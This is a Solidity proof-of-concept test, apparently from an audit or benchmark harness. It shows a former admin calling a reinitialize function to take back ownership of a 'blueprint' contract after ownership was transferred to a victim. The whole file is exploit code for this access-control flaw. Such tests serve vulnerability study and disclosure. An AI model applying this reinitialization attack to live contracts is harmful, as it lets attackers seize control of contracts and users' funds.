// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_199_L10_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        address admin = address(0xA11CE);
        address victim = address(0xB0B);

        _attacker(admin);
        _victim(victim);
        _protocol(address(blueprint));

        // Current owner is address(this). Make admin the owner, then transfer to victim.
        blueprint.transferOwnership(admin);

        vm.prank(admin);
        blueprint.transferOwnership(victim);

        // Compromised admin attempts to reinitialize and reclaim ownership.
        bytes memory data = abi.encodeWithSignature("initialize()");
        vm.prank(admin);
        bool ok = _bypass("adminReinitialize", address(blueprint), data);

        assertTrue(ok, "reinitialize did not succeed");
        assertEq(blueprint.owner(), admin, "ownership not reclaimed");
    }
}
